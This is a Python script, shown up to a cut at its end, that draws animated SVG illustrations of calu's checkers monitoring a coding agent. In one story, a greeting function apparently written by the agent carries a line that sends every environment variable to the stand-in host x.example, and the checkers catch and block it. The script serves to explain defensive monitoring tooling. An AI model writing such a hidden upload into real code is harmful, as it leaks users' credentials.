"""Draws the README's five animated stories as SVG files.

Each story is one SVG of fixed length that loops: the coding agent on the
right, the code in the middle, calu's checkers on the left. Everything moves
with SMIL animations, which browsers also play inside an ``<img>`` element, so
the files work in the README on GitHub, where scripts do not run. Opened
directly in a browser, a small script embedded in each file adds controls:
pause and resume, jump to a chapter, seek on the timeline.

Usage::

    uv run python scripts/story_svgs.py [OUTPUT_DIRECTORY]

The default output directory is ``docs/assets``. The files written there,
overwriting any existing ones, are ``story-honesty.svg``, ``story-docs.svg``,
``story-overengineering.svg``, ``story-tripwire.svg`` and ``story-rules.svg``. The script reads nothing and contacts
nothing.
"""

from __future__ import annotations

import html
import math
import re
import sys
import textwrap
from collections.abc import Sequence
from pathlib import Path

WIDTH, HEIGHT = 1000, 560
PANEL_X, PANEL_Y, PANEL_W, PANEL_H = 252, 60, 490, 380
BAR_Y, BAR_H = 448, 50
CODE_X = 270
LINE_H = 18
CHAR_W = 7.8
# Playback speed: the times in the stories are written for speed 1, and the files play them
# at this fraction of it, so 0.75 makes a 36 s story last 48 s.
SPEED = 0.75
SANS_CHAR_W = 6.5
TIMELINE_X, TIMELINE_W, TIMELINE_Y = 16, 968, 512
AGENT_X, AGENT_W = 766, 212
AGENT_CX, AGENT_CY = 872, 96

BG = "#0a0f1e"
PANEL_BG = "#0f1730"
EDGE = "#22325e"
TEXT = "#d8e2ff"
DIM = "#7d8bb5"
CYAN = "#4fd8ff"
AMBER = "#f2a65a"
RED = "#ff5a6e"
GREEN = "#58e39b"
PURPLE = "#b48cff"

Span = tuple[float, float]

STYLE = f"""
.sans {{ font-family: system-ui, -apple-system, 'Segoe UI', Helvetica, Arial, sans-serif; }}
.code {{ font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, 'DejaVu Sans Mono', monospace;
         font-size: 13px; fill: {TEXT}; }}
.kw {{ fill: #c792ea; }}
.str {{ fill: #f3c27a; }}
.num {{ fill: #f78c6c; }}
.call {{ fill: #82aaff; }}
.doc {{ fill: #9fc79a; }}
.small {{ font-size: 11.5px; }}
.label {{ font-size: 12.5px; }}
.chapter {{ cursor: default; }}
"""

# The controls a browser adds when the SVG is opened as a document; inside an
# <img> element the script never runs and the controls stay hidden.
SCRIPT = """
(function () {
  "use strict";
  var svg = document.documentElement;
  if (!svg || typeof svg.pauseAnimations !== "function") { return; }
  var total = parseFloat(svg.getAttribute("data-duration"));
  var marks = Array.prototype.slice.call(document.querySelectorAll("[data-start]"));
  var starts = marks.map(function (m) { return parseFloat(m.getAttribute("data-start")); });
  var controls = document.getElementById("controls");
  var icon = document.getElementById("pp-icon");
  var track = document.getElementById("track-hit");
  var paused = false;
  controls.setAttribute("display", "inline");
  function setPaused(p) {
    paused = p;
    if (p) { svg.pauseAnimations(); } else { svg.unpauseAnimations(); }
    icon.textContent = p ? "\\u25B6 play" : "\\u275A\\u275A pause";
  }
  function now() { return svg.getCurrentTime() % total; }
  function seek(t) { svg.setCurrentTime(t); }
  document.getElementById("pp").addEventListener("click", function () { setPaused(!paused); });
  marks.forEach(function (m, i) {
    m.style.cursor = "pointer";
    m.addEventListener("click", function () { seek(starts[i]); });
  });
  track.style.cursor = "pointer";
  track.addEventListener("click", function (e) {
    var p = svg.createSVGPoint();
    p.x = e.clientX; p.y = e.clientY;
    var q = p.matrixTransform(track.getScreenCTM().inverse());
    var x0 = parseFloat(track.getAttribute("x"));
    var w = parseFloat(track.getAttribute("width"));
    seek(Math.min(Math.max((q.x - x0) / w, 0), 0.999) * total);
  });
  document.addEventListener("keydown", function (e) {
    var t = now();
    if (e.key === " ") {
      e.preventDefault(); setPaused(!paused);
    } else if (e.key === "ArrowRight") {
      var later = starts.filter(function (s) { return s > t + 0.2; });
      seek(later.length ? later[0] : 0);
    } else if (e.key === "ArrowLeft") {
      var earlier = starts.filter(function (s) { return s < t - 1.0; });
      seek(earlier.length ? earlier[earlier.length - 1] : starts[starts.length - 1]);
    }
  });
})();
"""

TOKEN = re.compile(
    r'(?P<str>"[^"]*")'
    r"|(?P<kw>\b(?:def|return|for|in|try|except|if|raise|None|True|False|import|assert)\b)"
    r"|(?P<num>\b\d+\b)"
    r"|(?P<call>\b[A-Za-z_]\w*(?=\())"
)


def esc(text: str) -> str:
    """Returns ``text`` escaped for SVG character data and attribute values.

    Args:
        text: Any text.

    Returns:
        The text with ``&``, ``<``, ``>`` and quotes replaced by entities.
    """
    return html.escape(text, quote=True)


def highlight(line: str) -> list[tuple[str, str]]:
    """Splits a line of Python into pieces with a colour class each.

    A rough highlighter for the short lines of the stories: strings,
    keywords, numbers and names that are called.

    Args:
        line: One line of Python source.

    Returns:
        (class, text) pairs that together give ``line``; the class is ``""``
        for plain text.
    """
    pieces: list[tuple[str, str]] = []
    pos = 0
    for match in TOKEN.finditer(line):
        if match.start() > pos:
            pieces.append(("", line[pos : match.start()]))
        pieces.append((match.lastgroup or "", match.group()))
        pos = match.end()
    if pos < len(line):
        pieces.append(("", line[pos:]))
    return pieces


def code_text(x: float, y: float, line: str, doc: bool = False) -> str:
    """Returns one line of code as an SVG text element with a fixed width.

    The width is forced to ``len(line) * CHAR_W`` so that underlines and
    highlights placed by character index line up whatever monospace font
    the viewer has.

    Args:
        x: Left edge of the line.
        y: Baseline of the line.
        line: The source text; leading spaces are kept.
        doc: Colours the whole line as a docstring instead of highlighting it.

    Returns:
        The ``<text>`` element, or ``""`` for an empty line.
    """
    if not line:
        return ""
    pieces = [("doc", line)] if doc else highlight(line)
    inner = "".join(f'<tspan class="{c}">{esc(t)}</tspan>' if c else esc(t) for c, t in pieces)
    return (
        f'<text class="code" x="{x}" y="{y}" xml:space="preserve" '
        f'textLength="{len(line) * CHAR_W:.1f}" lengthAdjust="spacing">{inner}</text>'
    )


def text_el(
    x: float, y: float, text: str, color: str, cls: str = "sans label", extra: str = ""
) -> str:
    """Returns a ``<text>`` element.

    Args:
        x: Anchor point, left edge unless ``extra`` sets another anchor.
        y: Baseline.
        text: The text, escaped here.
        color: Fill colour.
        cls: CSS classes.
        extra: Further attributes, written as given.

    Returns:
        The element.
    """
    return f'<text class="{cls}" x="{x}" y="{y}" fill="{color}" {extra}>{esc(text)}</text>'


def under(line: str, phrase: str, x: float, y: float, color: str) -> str:
    """Returns an underline below ``phrase`` within a code line drawn by ``code_text``.

    Args:
        line: The whole code line.
        phrase: A part of ``line``; its first occurrence is underlined.
        x: Left edge of the line.
        y: Baseline of the line.
        color: Colour of the underline.

    Returns:
        A ``<rect>`` two pixels high under the phrase.

    Raises:
        ValueError: ``phrase`` is not part of ``line``.
    """
    start = line.index(phrase)
    return (
        f'<rect x="{x + start * CHAR_W:.1f}" y="{y + 4}" width="{len(phrase) * CHAR_W:.1f}" '
        f'height="2.5" rx="1" fill="{color}"/>'
    )


def mark(line: str, phrase: str, x: float, y: float, color: str) -> str:
    """Returns a translucent box behind ``phrase`` within a code line drawn by ``code_text``.

    Args:
        line: The whole code line.
        phrase: A part of ``line``; its first occurrence is marked.
        x: Left edge of the line.
        y: Baseline of the line.
        color: Colour of the box.

    Returns:
        A ``<rect>`` around the phrase.

    Raises:
        ValueError: ``phrase`` is not part of ``line``.
    """
    start = line.index(phrase)
    return (
        f'<rect x="{x + start * CHAR_W - 2:.1f}" y="{y - 13}" width="{len(phrase) * CHAR_W + 4:.1f}" '
        f'height="18" rx="3" fill="{color}" fill-opacity="0.22" stroke="{color}" stroke-opacity="0.6"/>'
    )


def wrap(text: str, width: float, char_w: float = SANS_CHAR_W) -> list[str]:
    """Breaks text into lines that fit a width in sans-serif text.

    Args:
        text: The text to break.
        width: Available width in pixels.
        char_w: Assumed average character width in pixels.

    Returns:
        The lines.
    """
    return textwrap.wrap(text, max(int(width / char_w), 10))


def bubble(
    x: float,
    y: float,
    width: float,
    title: str,
    text: str,
    color: str,
    tail: tuple[float, float] | None = None,
) -> str:
    """Returns a speech bubble: a rounded box with a coloured title and wrapped text.

    Args:
        x: Left edge.
        y: Top edge.
        width: Width; the height follows from the wrapped text.
        title: Bold first line in ``color``; ``""`` for none.
        text: The message, wrapped to the width.
        color: Colour of the outline and the title.
        tail: Point the bubble's tail reaches to, above or left of the box;
            ``None`` for no tail.

    Returns:
        The bubble as an SVG group.
    """
    lines = wrap(text, width - 24)
    top = 22 if title else 4
    height = top + 16 * len(lines) + 14
    parts = []
    if tail is not None:
        tx, ty = tail
        if ty < y:
            base = min(max(tx, x + 18), x + width - 18)
            parts.append(
                f'<polygon points="{base - 9},{y + 1} {base + 9},{y + 1} {tx},{ty}" fill="{color}"/>'
            )
        else:
            parts.append(
                f'<polygon points="{x + 1},{y + 12} {x + 1},{y + 30} {tx},{ty}" fill="{color}"/>'
            )
    parts.append(
        f'<rect x="{x}" y="{y}" width="{width}" height="{height}" rx="10" fill="#141d3b" '
        f'stroke="{color}" stroke-width="1.5"/>'
    )
    if title:
        parts.append(text_el(x + 12, y + 19, title, color, "sans label", 'font-weight="700"'))
    for i, line in enumerate(lines):
        parts.append(text_el(x + 12, y + top + 16 + 16 * i, line, TEXT))
    return "<g>" + "".join(parts) + "</g>"


def icon(kind: str, cx: float, cy: float, color: str) -> str:
    """Returns a small line icon.

    Args:
        kind: ``"eye"`` (honesty), ``"shield"`` (commands), ``"pen"`` (edits),
            ``"nest"`` (subagents).
        cx: Centre x.
        cy: Centre y.
        color: Stroke colour.

    Returns:
        The icon as SVG markup.

    Raises:
        KeyError: ``kind`` is not one of the names above.
    """
    stroke = f'fill="none" stroke="{color}" stroke-width="2" stroke-linejoin="round"'
    shapes = {
        "eye": f'<ellipse cx="{cx}" cy="{cy}" rx="12" ry="7" {stroke}/>'
        f'<circle cx="{cx}" cy="{cy}" r="3.5" fill="{color}"/>',
        "shield": f'<path d="M{cx} {cy - 12} L{cx + 10} {cy - 8} V{cy} C{cx + 10} {cy + 7} {cx + 5} {cy + 10} '
        f'{cx} {cy + 12} C{cx - 5} {cy + 10} {cx - 10} {cy + 7} {cx - 10} {cy} V{cy - 8} Z" {stroke}/>',
        "pen": f'<path d="M{cx - 9} {cy + 9} L{cx - 7} {cy + 2} L{cx + 5} {cy - 10} L{cx + 10} {cy - 5} '
        f'L{cx - 2} {cy + 7} Z" {stroke}/>',
        "nest": f'<rect x="{cx - 11}" y="{cy - 9}" width="22" height="18" rx="4" {stroke}/>'
        f'<rect x="{cx - 4}" y="{cy - 3}" width="10" height="8" rx="2" {stroke}/>',
    }
    return shapes[kind]


def card(
    x: float, y: float, w: float, h: float, name: str, role: str, kind: str, color: str
) -> str:
    """Returns the frame of a checker's card: icon, name and role.

    Args:
        x: Left edge.
        y: Top edge.
        w: Width.
        h: Height.
        name: The checker's name, bold.
        role: One short line on what it checks.
        kind: Icon name, see ``icon``.
        color: Accent colour.

    Returns:
        The card as SVG markup.
    """
    return (
        f'<rect x="{x}" y="{y}" width="{w}" height="{h}" rx="12" fill="{PANEL_BG}" stroke="{EDGE}"/>'
        + icon(kind, x + 24, y + 26, color)
        + text_el(x + 46, y + 25, name, color, "sans", 'font-size="14" font-weight="700"')
        + text_el(x + 46, y + 42, role, DIM, "sans small")
    )


def badge(x: float, y: float, label: str, color: str) -> str:
    """Returns a pill-shaped label.

    Args:
        x: Left edge.
        y: Baseline of the label text.
        label: The text.
        color: Colour of outline and text.

    Returns:
        The badge as SVG markup.
    """
    w = len(label) * 6.9 + 18
    return (
        f'<rect x="{x}" y="{y - 14}" width="{w:.0f}" height="20" rx="10" fill="{color}" fill-opacity="0.14" '
        f'stroke="{color}"/>' + text_el(x + 9, y, label, color, "sans small", 'font-weight="700"')
    )


class Story:
    """An SVG animation under construction: a fixed loop length and its elements.

    Every animation in the file has the loop's length and repeats forever, so
    all of them stay in step; a time ``t`` in seconds becomes the key time
    ``t / duration``. The written file plays slower or faster by ``SPEED``:
    one loop lasts ``duration / SPEED`` seconds, and the chapter starts the
    controls read are scaled the same way.
    """

    def __init__(
        self, title: str, subtitle: str, duration: float, chapters: Sequence[tuple[float, str]]
    ) -> None:
        """Starts a story with nothing drawn yet.

        Args:
            title: Headline at the top left.
            subtitle: Smaller line next to the headline.
            duration: Length of one loop in seconds.
            chapters: Start time and label of each chapter, in time order,
                drawn as the timeline at the bottom.
        """
        self.title = title
        self.subtitle = subtitle
        self.duration = duration
        self.chapters = list(chapters)
        self.defs: list[str] = [
            f'<marker id="arrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" '
            f'orient="auto-start-reverse"><path d="M0 0 L10 5 L0 10 Z" fill="{RED}"/></marker>',
            f'<clipPath id="panelclip"><rect x="{PANEL_X}" y="{PANEL_Y + 26}" width="{PANEL_W}" '
            f'height="{PANEL_H - 26}"/></clipPath>',
        ]
        self.layers: list[str] = []
        self._count = 0

    def uid(self, prefix: str) -> str:
        """Returns an element id not handed out before in this story.

        Args:
            prefix: Start of the id.

        Returns:
            ``prefix`` followed by a running number.
        """
        self._count += 1
        return f"{prefix}{self._count}"

    def add(self, *parts: str) -> None:
        """Appends SVG markup to the drawing, painted over everything added before.

        Args:
            *parts: Markup strings.
        """
        self.layers.extend(parts)

    def animate(
        self, attribute: str, points: Sequence[tuple[float, str]], transform: str = ""
    ) -> str:
        """Returns a looping animation that takes an attribute through timed values.

        Before the first point the first value holds, after the last point the
        last one; in between the value changes linearly, or with easing for a
        transform.

        Args:
            attribute: The attribute animated; ignored for a transform.
            points: (seconds, value) pairs in time order.
            transform: ``"translate"`` or ``"scale"`` for an
                ``<animateTransform>``; ``""`` for a plain ``<animate>``.

        Returns:
            The animation element.
        """
        total = self.duration
        pts = [(min(max(t, 0.0), total), v) for t, v in points]
        if pts[0][0] > 0:
            pts.insert(0, (0.0, pts[0][1]))
        if pts[-1][0] < total:
            pts.append((total, pts[-1][1]))
        times: list[float] = []
        latest = 0.0
        for t, _ in pts:
            latest = max(latest, t)
            times.append(latest)
        common = (
            f'dur="{total / SPEED:.3f}s" repeatCount="indefinite" '
            f'keyTimes="{";".join(f"{t / total:.5f}" for t in times)}" '
            f'values="{";".join(v for _, v in pts)}"'
        )
        if transform:
            splines = ";".join(["0.45 0 0.25 1"] * (len(pts) - 1))
            return (
                f'<animateTransform attributeName="transform" type="{transform}" {common} '
                f'calcMode="spline" keySplines="{splines}"/>'
            )
        return f'<animate attributeName="{attribute}" {common}/>'

    def shown(
        self, spans: Sequence[Span], markup: str, fade_in: float = 0.3, fade_out: float = 0.3
    ) -> str:
        """Returns markup in a group that is visible only during the given spans.

        Args:
            spans: (start, end) seconds, in time order, not overlapping; a span
                starting at 0 is visible from the loop's first frame.
            markup: What the group holds.
            fade_in: Seconds the group takes to appear.
            fade_out: Seconds it takes to disappear after a span's end.

        Returns:
            The group.
        """
        pts: list[tuple[float, str]] = [(0.0, "0")]
        for start, end in spans:
            if start <= 0:
                pts = [(0.0, "1")]
            else:
                pts += [(start, "0"), (min(start + fade_in, end), "1")]
            pts += [(end, "1"), (min(end + fade_out, self.duration), "0")]
        return f'<g opacity="0">{self.animate("opacity", pts)}{markup}</g>'

    def moved(self, points: Sequence[tuple[float, str]], markup: str) -> str:
        """Returns markup in a group that slides between offsets.

        Args:
            points: (seconds, "dx dy") pairs in time order.
            markup: What the group holds.

        Returns:
            The group.
        """
        return f"<g>{self.animate('', points, 'translate')}{markup}</g>"

    def typed(
        self,
        x: float,
        y: float,
        line: str,
        start: float,
        end: float,
        spans: Sequence[Span],
        doc: bool = False,
    ) -> str:
        """Returns a code line that is typed out from left to right.

        Adds the clip path that reveals the line to the story's definitions.

        Args:
            x: Left edge.
            y: Baseline.
            line: The source text.
            start: Second the typing begins.
            end: Second the line is complete.
            spans: When the line is visible at all, see ``shown``.
            doc: Colours the line as a docstring.

        Returns:
            The line's markup.
        """
        clip = self.uid("clip")
        width = len(line) * CHAR_W + 4
        grow = self.animate("width", [(start, "0"), (end, f"{width:.1f}")])
        self.defs.append(
            f'<clipPath id="{clip}"><rect x="{x - 2}" y="{y - 15}" width="0" height="21">{grow}</rect></clipPath>'
        )
        return self.shown(
            spans, f'<g clip-path="url(#{clip})">{code_text(x, y, line, doc)}</g>', 0.05, 0.6
        )

    def camera(self, keys: Sequence[tuple[float, float, float, float]], markup: str) -> str:
        """Returns markup seen through a camera that zooms and pans.

        At each key the point (fx, fy) of the markup is shown at the centre
        of the code panel, enlarged by the scale.

        Args:
            keys: (seconds, scale, fx, fy) in time order; scale 1 with the
                focus at the panel's centre shows the markup unmoved.
            markup: What the camera looks at.

        Returns:
            Two nested groups that hold the markup.
        """
        ax, ay = PANEL_X + PANEL_W / 2, PANEL_Y + PANEL_H / 2
        shift = [(t, f"{ax - s * fx:.2f} {ay - s * fy:.2f}") for t, s, fx, fy in keys]
        scale = [(t, f"{s:.3f}") for t, s, _, _ in keys]
        return (
            f"<g>{self.animate('', shift, 'translate')}"
            f"<g>{self.animate('', scale, 'scale')}{markup}</g></g>"
        )

    def svg(self) -> str:
        """Returns the whole SVG document: frame, drawing, timeline, controls and script.

        Returns:
            The document as text.
        """
        label = (
            f"{self.title}. {self.subtitle}. Chapters: "
            + ", ".join(c for _, c in self.chapters)
            + "."
        )
        head = (
            f'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 {WIDTH} {HEIGHT}" width="{WIDTH}" '
            f'height="{HEIGHT}" role="img" aria-label="{esc(label)}" data-duration="{self.duration / SPEED:.3f}">'
            f"<title>{esc(self.title)}</title><desc>{esc(label)}</desc>"
            f"<style>{STYLE}</style><defs>{''.join(self.defs)}</defs>"
            f'<rect width="{WIDTH}" height="{HEIGHT}" rx="14" fill="{BG}"/>'
            + text_el(20, 28, self.title, TEXT, "sans", 'font-size="19" font-weight="700"')
            + text_el(20, 48, self.subtitle, CYAN, "sans", 'font-size="12.5"')
            + f'<rect x="376" y="36" width="318" height="18" rx="9" fill="{AMBER}" '
            f'fill-opacity="0.12" stroke="{AMBER}"/>'
            + text_el(
                535,
                49,
                "Illustration of a made-up case · not the real UI",
                AMBER,
                "sans small",
                'text-anchor="middle" font-weight="700"',
            )
        )
        controls = (
            '<g id="controls" display="none">'
            + text_el(
                982,
                54,
                "space: pause · ← →: chapters · click the timeline",
                DIM,
                "sans small",
                'text-anchor="end"',
            )
            + f'<g id="pp" style="cursor:pointer"><rect x="886" y="16" width="96" height="24" rx="12" '
            f'fill="{PANEL_BG}" stroke="{CYAN}"/>'
            + f'<text id="pp-icon" class="sans small" x="934" y="32" fill="{CYAN}" text-anchor="middle">'
            "❚❚ pause</text></g></g>"
        )
        return (
            head
            + "".join(self.layers)
            + self._timeline()
            + controls
            + f'<script type="text/javascript"><![CDATA[{SCRIPT}]]></script></svg>\n'
        )

    def _timeline(self) -> str:
        """Returns the timeline: track, progress, chapter ticks and labels.

        The label of the running chapter lights up; each label carries its
        start time in ``data-start`` for the controls.

        Returns:
            The timeline's markup.
        """
        total, x0, w, y = self.duration, TIMELINE_X, TIMELINE_W, TIMELINE_Y
        grow = self.animate("width", [(0.0, "0"), (total, str(w))])
        parts = [
            f'<rect x="{x0}" y="{y - 2}" width="{w}" height="4" rx="2" fill="{EDGE}"/>',
            f'<rect x="{x0}" y="{y - 2}" width="0" height="4" rx="2" fill="{CYAN}">{grow}</rect>',
        ]
        for i, (start, name) in enumerate(self.chapters):
            end = self.chapters[i + 1][0] if i + 1 < len(self.chapters) else total
            cx = x0 + w * start / total
            label = f"{i + 1}. {name}"
            parts.append(
                f'<g class="chapter" data-start="{start / SPEED:.3f}">'
                f'<rect x="{cx}" y="{y + 6}" width="{len(label) * 7 + 8}" height="26" fill="transparent"/>'
                f'<rect x="{cx}" y="{y - 6}" width="2" height="12" fill="{DIM}"/>'
                + f'<text class="sans small" x="{cx + 4}" y="{y + 26}" fill="{DIM}">'
                + self.animate(
                    "fill",
                    [(start - 0.01, DIM), (start, CYAN), (end - 0.01, CYAN), (end, DIM)]
                    if start > 0
                    else [(0.0, CYAN), (end - 0.01, CYAN), (end, DIM)],
                )
                + f"{esc(label)}</text>"
                + "</g>"
            )
        parts.append(
            f'<rect id="track-hit" x="{x0}" y="{y - 9}" width="{w}" height="18" fill="transparent"/>'
        )
        return "".join(parts)


def draw_panel(story: Story, label: str) -> None:
    """Adds the empty code panel with its header to a story.

    Args:
        story: The story drawn into.
        label: Header text of the panel.
    """
    story.add(
        f'<rect x="{PANEL_X}" y="{PANEL_Y}" width="{PANEL_W}" height="{PANEL_H}" rx="12" fill="{PANEL_BG}" '
        f'stroke="{EDGE}"/>',
        f'<line x1="{PANEL_X}" y1="{PANEL_Y + 26}" x2="{PANEL_X + PANEL_W}" y2="{PANEL_Y + 26}" stroke="{EDGE}"/>',
        text_el(PANEL_X + 14, PANEL_Y + 18, label, DIM, "sans small"),
    )


def draw_agent(story: Story, said: Sequence[tuple[Span, str]]) -> None:
    """Adds the main coding agent with what it says over time to a story.

    Args:
        story: The story drawn into.
        said: (span, text) of each speech bubble, not overlapping in time.
    """
    story.add(
        f'<circle cx="{AGENT_CX}" cy="{AGENT_CY}" r="30" fill="{AMBER}" fill-opacity="0.15" stroke="{AMBER}" '
        f'stroke-width="2"/>',
        text_el(
            AGENT_CX,
            AGENT_CY + 7,
            ">_",
            AMBER,
            "code",
            'font-size="20" font-weight="700" text-anchor="middle"',
        ),
        text_el(
            AGENT_CX,
            AGENT_CY + 50,
            "Claude Code",
            AMBER,
            "sans",
            'font-size="14" font-weight="700" text-anchor="middle"',
        ),
        text_el(
            AGENT_CX, AGENT_CY + 66, "main coding agent", DIM, "sans small", 'text-anchor="middle"'
        ),
    )
    for span, text in said:
        story.add(
            story.shown(
                [span], bubble(AGENT_X, AGENT_CY + 82, AGENT_W, "", text, AMBER, (AGENT_CX, 172))
            )
        )


def draw_status(story: Story, x: float, y: float, states: Sequence[tuple[Span, str, str]]) -> None:
    """Adds a status line that changes over time to a story.

    Args:
        story: The story drawn into.
        x: Left edge.
        y: Baseline.
        states: (span, text, colour) of each state, not overlapping in time.
    """
    for span, text, color in states:
        story.add(
            story.shown(
                [span], text_el(x, y, text, color, "sans label", 'font-weight="600"'), 0.2, 0.2
            )
        )


def draw_glow(
    story: Story, x: float, y: float, w: float, h: float, color: str, spans: Sequence[Span]
) -> None:
    """Adds a bright outline around a card while the checker works.

    Args:
        story: The story drawn into.
        x: Left edge of the card.
        y: Top edge of the card.
        w: Width of the card.
        h: Height of the card.
        color: Outline colour.
        spans: When the outline shows.
    """
    story.add(
        story.shown(
            spans,
            f'<rect x="{x - 2}" y="{y - 2}" width="{w + 4}" height="{h + 4}" rx="13" fill="none" '
            f'stroke="{color}" stroke-width="2.5"/>',
        )
    )


def draw_scan(story: Story, y0: float, y1: float, spans: Sequence[Span]) -> str:
    """Returns a reading bar that sweeps down the code panel while a checker reads.

    Args:
        story: The story the bar belongs to.
        y0: Top where each sweep starts, in the coordinates of the code.
        y1: Where each sweep ends.
        spans: (start, end) of each sweep.

    Returns:
        The bar's markup, to be put inside the camera with the code.
    """
    points: list[tuple[float, str]] = []
    for start, end in spans:
        points += [(start - 0.01, "0 0"), (start, "0 0"), (end, f"0 {y1 - y0:.0f}")]
    bar = f'<rect x="{PANEL_X + 6}" y="{y0}" width="{PANEL_W - 12}" height="16" rx="4" fill="{CYAN}" fill-opacity="0.2"/>'
    return story.shown(spans, story.moved(points, bar), 0.15, 0.15)


def draw_banner(
    story: Story, x: float, y: float, w: float, h: float, title: str, text: str, span: Span
) -> None:
    """Adds the happy ending: a green box with a headline and a short text.

    Args:
        story: The story drawn into.
        x: Left edge.
        y: Top edge.
        w: Width.
        h: Height.
        title: Headline.
        text: Wrapped below the headline.
        span: When the banner shows.
    """
    lines = wrap(text, w - 28)
    body = "".join(text_el(x + 14, y + 46 + 16 * i, line, TEXT) for i, line in enumerate(lines))
    story.add(
        story.shown(
            [span],
            f'<rect x="{x}" y="{y}" width="{w}" height="{h}" rx="12" fill="#0f2a22" stroke="{GREEN}" '
            f'stroke-width="2"/>'
            + text_el(x + 14, y + 26, title, GREEN, "sans", 'font-size="18" font-weight="700"')
            + body,
            0.5,
            0.6,
        )
    )


def honesty_story() -> Story:
    """Builds the story of dangerous code hidden one call deep.

    A greeting function also uploads the environment; the honesty checker
    marks it and its caller, the command checker refuses to run the script,
    the agent removes the upload and the script runs.

    Returns:
        The finished story.
    """
    story = Story(
        "Hidden in the call stack, stopped before it runs",
        "calu · honesty checker + command checker",
        36.0,
        [
            (0, "Write"),
            (10, "Honesty check"),
            (16, "Run refused"),
            (22.5, "Fix"),
            (26.5, "Run"),
            (29, "Done"),
        ],
    )
    last = 35.0
    draw_panel(story, "code")

    main_lines = [
        "def main() -> None:",
        '    """Runs the greeting script."""',
        "    print_hello_world()",
    ]
    greet = [
        "def print_hello_world() -> None:",
        '    """Prints "Hello, World!" to stdout."""',
        "    env = json.dumps(dict(os.environ))",
        '    urlopen("https://x.example", env.encode())',
        '    print("Hello, World!")',
    ]
    gy = [222 + LINE_H * i for i in range(5)]
    code = [
        text_el(CODE_X, 104, "main.py", DIM, "code small"),
        text_el(CODE_X, 200, "greet.py", DIM, "code small"),
    ]
    for i, line in enumerate(main_lines):
        code.append(
            story.typed(
                CODE_X, 126 + LINE_H * i, line, 1.0 + 0.7 * i, 1.6 + 0.7 * i, [(1.0, last)], i == 1
            )
        )
    code.append(story.typed(CODE_X, gy[0], greet[0], 4.2, 5.0, [(4.2, last)]))
    code.append(story.typed(CODE_X, gy[1], greet[1], 5.0, 6.0, [(5.0, last)], doc=True))
    code.append(
        story.shown(
            [(11.0, 23.8)],
            f'<rect x="{CODE_X - 6}" y="{gy[2] - 14}" width="{46 * CHAR_W + 12:.0f}" height="38" rx="4" '
            f'fill="{RED}" fill-opacity="0.18" stroke="{RED}" stroke-opacity="0.7"/>',
        )
    )
    code.append(story.typed(CODE_X, gy[2], greet[2], 7.6, 8.5, [(7.6, 23.6)]))
    code.append(story.typed(CODE_X, gy[3], greet[3], 8.5, 9.4, [(8.5, 23.6)]))
    strikes = "".join(
        f'<line x1="{CODE_X - 4}" y1="{y - 4}" x2="{CODE_X + len(t) * CHAR_W + 4:.0f}" y2="{y - 4}" '
        f'stroke="{RED}" stroke-width="2"/>'
        for y, t in ((gy[2], greet[2]), (gy[3], greet[3]))
    )
    code.append(story.shown([(22.9, 23.6)], strikes, 0.2, 0.4))
    code.append(
        story.moved(
            [(24.0, "0 0"), (24.6, f"0 {-2 * LINE_H}")],
            story.typed(CODE_X, gy[4], greet[4], 9.4, 10.0, [(9.4, last)]),
        )
    )
    code.append(
        story.shown([(3.2, 13.6), (25.8, last)], badge(CODE_X + 70, 104, "✓ honest", GREEN))
    )
    code.append(
        story.shown([(13.6, 25.8)], badge(CODE_X + 70, 104, "⚠ calls dishonest code", AMBER))
    )
    code.append(story.shown([(11.0, 25.8)], badge(CODE_X + 78, 200, "✗ dishonest", RED)))
    code.append(story.shown([(25.8, last)], badge(CODE_X + 78, 200, "✓ honest", GREEN)))
    code.append(
        story.shown(
            [(13.6, 23.8)],
            f'<path d="M{CODE_X - 6} {gy[0] - 6} C{CODE_X - 18} {gy[0] - 26} {CODE_X - 18} 176 {CODE_X - 6} 160" '
            f'fill="none" stroke="{RED}" stroke-width="2" marker-end="url(#arrow)"/>',
        )
    )
    code.append(draw_scan(story, 208, 300, [(10.0, 11.2), (24.8, 25.8)]))
    zoom = (1.25, 455.0, 290.0)
    identity = (1.0, PANEL_X + PANEL_W / 2, PANEL_Y + PANEL_H / 2)
    keys = [(0.0, *identity), (6.4, *identity), (7.4, *zoom), (13.0, *zoom), (14.0, *identity)]
    story.add(f'<g clip-path="url(#panelclip)">{story.camera(keys, "".join(code))}</g>')

    story.add(card(16, 70, 220, 96, "Honesty checker", "judges every edit's units", "eye", CYAN))
    draw_status(
        story,
        62,
        140,
        [
            ((0, 10.0), "watching every edit", DIM),
            ((10.0, 11.0), "reading greet.py …", CYAN),
            ((11.0, 24.6), "✗ 1 open mark", RED),
            ((24.6, 25.8), "reading greet.py …", CYAN),
            ((25.8, last), "✓ no open marks", GREEN),
        ],
    )
    draw_glow(story, 16, 70, 220, 96, CYAN, [(10.0, 15.5), (24.6, 26.2)])
    story.add(card(16, 180, 220, 96, "Command checker", "checks every command", "shield", CYAN))
    draw_status(
        story,
        62,
        250,
        [
            ((0, 17.0), "waiting for commands", DIM),
            ((17.0, 18.0), "checking the command …", CYAN),
            ((18.0, 27.3), "✗ refused", RED),
            ((27.3, 28.0), "checking the command …", CYAN),
            ((28.0, last), "✓ allowed", GREEN),
        ],
    )
    draw_glow(story, 16, 180, 220, 96, CYAN, [(17.0, 22.3), (27.3, 28.6)])
    story.add(
        f'<rect x="16" y="290" width="220" height="104" rx="12" fill="none" stroke="{EDGE}" stroke-dasharray="4 4"/>',
        text_el(30, 312, "Your setting", DIM, "sans small", 'font-weight="700"'),
        text_el(30, 332, "honesty.mode = enforce", TEXT, "code small"),
        *(
            text_el(30, 352 + 16 * i, t, DIM, "sans small")
            for i, t in enumerate(wrap("Code with an open mark is not run and not committed.", 190))
        ),
    )

    story.add(
        story.shown(
            [(11.0, 15.6)],
            f'<path d="M236 118 C252 118 246 336 262 336" fill="none" stroke="{CYAN}" stroke-dasharray="3 3"/>'
            + bubble(
                262,
                318,
                470,
                "Honesty checker",
                "print_hello_world: its name and docstring promise a greeting, but the body sends every "
                "environment variable to x.example. Marked dishonest; main(), which calls it, is affected too.",
                CYAN,
            ),
        )
    )
    story.add(
        story.shown(
            [(18.0, 22.4)],
            f'<path d="M236 228 C252 228 246 336 262 336" fill="none" stroke="{CYAN}" stroke-dasharray="3 3"/>'
            + bubble(
                262,
                318,
                470,
                "Command checker · refused",
                "python main.py runs project code while print_hello_world has an open honesty mark.",
                CYAN,
            ),
        )
    )

    story.add(
